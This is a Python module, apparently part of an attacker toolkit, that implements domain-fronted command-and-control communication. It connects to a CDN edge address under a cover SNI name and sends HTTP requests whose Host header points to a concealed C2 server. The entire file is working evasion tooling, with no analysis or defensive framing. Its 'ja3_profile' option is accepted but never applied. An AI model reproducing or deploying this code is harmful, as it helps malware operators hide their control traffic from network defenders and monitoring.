import ssl
import socket
import logging
from dataclasses import dataclass
from typing import Optional

logger = logging.getLogger("C2-Fronting")


@dataclass
class FrontingConfig:
    cdn_edge_ip: str
    cover_sni: str
    c2_host: str
    c2_port: int = 443
    alpn: list = None
    ja3_profile: str = "chrome_120"

    def __post_init__(self):
        if self.alpn is None:
            self.alpn = ["h2", "http/1.1"]


def build_ssl_context(profile_name: str, alpn: list) -> ssl.SSLContext:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = True
    ctx.verify_mode = ssl.CERT_REQUIRED
    ctx.minimum_version = ssl.TLSVersion.TLSv1_2
    ctx.maximum_version = ssl.TLSVersion.TLSv1_3
    try:
        ctx.set_alpn_protocols(alpn)
    except NotImplementedError:
        pass
    ctx.options &= ~ssl.OP_NO_TICKET
    return ctx


class FrontedConnection:
    def __init__(self, cfg: FrontingConfig):
        self.cfg = cfg
        self.sock: Optional[socket.socket] = None

    def connect(self) -> None:
        ctx = build_ssl_context(self.cfg.ja3_profile, self.cfg.alpn)
        raw = socket.create_connection(
            (self.cfg.cdn_edge_ip, self.cfg.c2_port), timeout=15)
        self.sock = ctx.wrap_socket(raw, server_hostname=self.cfg.cover_sni)

    def send_http(self, method: str, path: str, headers: dict,
                  body: bytes = b"") -> bytes:
        if self.sock is None:
            self.connect()
        assert self.sock is not None
        hdrs = dict(headers)
        hdrs["Host"] = self.cfg.c2_host
        hdrs["Connection"] = "close"
        if body:
            hdrs["Content-Length"] = str(len(body))
        request = f"{method} {path} HTTP/1.1\r\n"
        for k, v in hdrs.items():
            request += f"{k}: {v}\r\n"
        request += "\r\n"
        self.sock.sendall(request.encode() + body)
        response = b""
        while True:
            chunk = self.sock.recv(65536)
            if not chunk:
                break
            response += chunk
        self.sock.close()
        self.sock = None
        return response
